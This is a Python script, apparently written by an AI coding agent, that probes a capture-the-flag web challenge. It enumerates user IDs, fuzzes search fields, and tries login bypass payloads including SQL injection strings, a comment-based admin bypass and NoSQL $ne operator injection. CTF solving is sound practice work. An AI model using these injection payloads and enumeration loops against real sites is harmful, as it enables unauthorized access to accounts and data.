#!/usr/bin/env python3
import html
import http.cookiejar
import itertools
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"


def clean(text):
    text = re.sub(r"<script.*?</script>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", html.unescape(text)).strip()


def flagish(text):
    return re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(text))


def opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar)), jar


def request(op, path="/", data=None, method=None):
    url = urllib.parse.urljoin(BASE, path)
    body = None
    headers = {"User-Agent": "codex-farmer3-probe/1.0"}
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with op.open(req, timeout=12) as r:
            return r.status, dict(r.headers), r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def forms(text):
    found = []
    for form in re.findall(r"<form\\b.*?</form>", text, re.I | re.S):
        action = re.search(r"action=[\"']?([^\"' >]+)", form, re.I)
        method = re.search(r"method=[\"']?([^\"' >]+)", form, re.I)
        inputs = []
        for m in re.finditer(r"<(?:input|button|select)\\b[^>]*>", form, re.I):
            tag = m.group(0)
            name = re.search(r"name=[\"']?([^\"' >]+)", tag, re.I)
            value = re.search(r"value=[\"']?([^\"'>]*)", tag, re.I)
            typ = re.search(r"type=[\"']?([^\"' >]+)", tag, re.I)
            if name:
                inputs.append((html.unescape(name.group(1)), html.unescape(value.group(1) if value else ""), typ.group(1) if typ else ""))
        found.append((action.group(1) if action else "", method.group(1) if method else "", inputs))
    return found


def summarize(label, status, headers, text, maxchars=1400):
    card_count = text.count('<div class="card">')
    print(f"\\n=== {label} status={status} len={len(text)} cards={card_count} flags={flagish(text)}")
    print(f"headers: content-type={headers.get('Content-Type')} location={headers.get('Location')}")
    print(f"names: {names(text)[:20]}")
    fs = forms(text)
    if fs:
        print("forms:")
        for f in fs:
            print(f"  action={f[0]!r} method={f[1]!r} inputs={f[2]}")
    print(clean(text)[:maxchars])


def main():
    op, jar = opener()
    status, headers, home = request(op, "/")
    summarize("GET /", status, headers, home)
    with open("home.html", "w", encoding="utf-8") as f:
        f.write(home)

    ids = sorted({int(x) for x in re.findall(r"[?&]id=(\\d+)", home)})
    print(f"\\nids_on_home={ids}")
    for i in list(range(0, max(ids + [20]) + 6)):
        status, headers, text = request(op, f"/?id={i}")
        c = clean(text)
        interesting = flagish(text) or "Administrator" in c or "User not found" not in c or i in ids[:3]
        if interesting:
            summarize(f"GET /?id={i}", status, headers, text, 900)

    search_cases = [
        ("all_blank", {"search": "search", "user##organization": ""}),
        ("org_percent", {"search": "search", "user##organization": "%"}),
        ("org_underscore", {"search": "search", "user##organization": "_"}),
        ("org_quote", {"search": "search", "user##organization": "'"}),
        ("region_all", {"search": "search", "user_attribute##region": "%"}),
        ("farmer_all", {"search": "search", "user_attribute##farmer_type": "%"}),
        ("field_flag", {"search": "search", "user##flag": "%"}),
        ("attr_flag", {"search": "search", "user_attribute##flag": "%"}),
        ("admin_login", {"search": "search", "user##login": "Administrator"}),
    ]
    for label, data in search_cases:
        status, headers, text = request(op, "/", data)
        summarize(f"POST search {label} {data}", status, headers, text, 900)

    login_cases = [
        ("administrator_blank", {"login": "login", "user##login": "Administrator", "user##password": ""}),
        ("administrator_admin", {"login": "login", "user##login": "Administrator", "user##password": "admin"}),
        ("admin_comment", {"login": "login", "user##login": "Administrator' -- ", "user##password": "x"}),
        ("or_true", {"login": "login", "user##login": "' OR '1'='1", "user##password": "' OR '1'='1"}),
        ("array_password", {"login": "login", "user##login": "Administrator", "user##password[]": "x"}),
        ("ne_password", {"login": "login", "user##login": "Administrator", "user##password[$ne]": "x"}),
    ]
    for label, data in login_cases:
        op2, jar2 = opener()
        status, headers, text = request(op2, "/", data)
        summarize(f"POST login {label} cookies={[c.name+'='+c.value for c in jar2]}", status, headers, text, 1100)
        status2, headers2, follow = request(op2, "/")
        summarize(f"FOLLOW / after {label}", status2, headers2, follow, 700)

    candidate_fields = [
        "user##id", "user##login", "user##password", "user##organization", "user##name",
        "user##firstname", "user##lastname", "user##role", "user##admin", "user##is_admin",
        "user##flag", "user_attribute##user_id", "user_attribute##key", "user_attribute##value",
        "user_attribute##region", "user_attribute##farmer_type", "user_attribute##flag",
    ]
    candidate_values = ["Administrator", "admin", "FLAG", "FLAG-", "%", "_", "'", "\"", "0", "1", "true", ""]
    for field, value in itertools.product(candidate_fields, candidate_values):
        status, headers, text = request(op, "/", {"search": "search", field: value})
        c = clean(text)
        cc = text.count('<div class="card">')
        if flagish(text) or "Warning" in c or "Administrator" in c or cc not in (0, 20):
            summarize(f"FIELD {field}={value!r}", status, headers, text, 700)


if __name__ == "__main__":
    sys.exit(main())
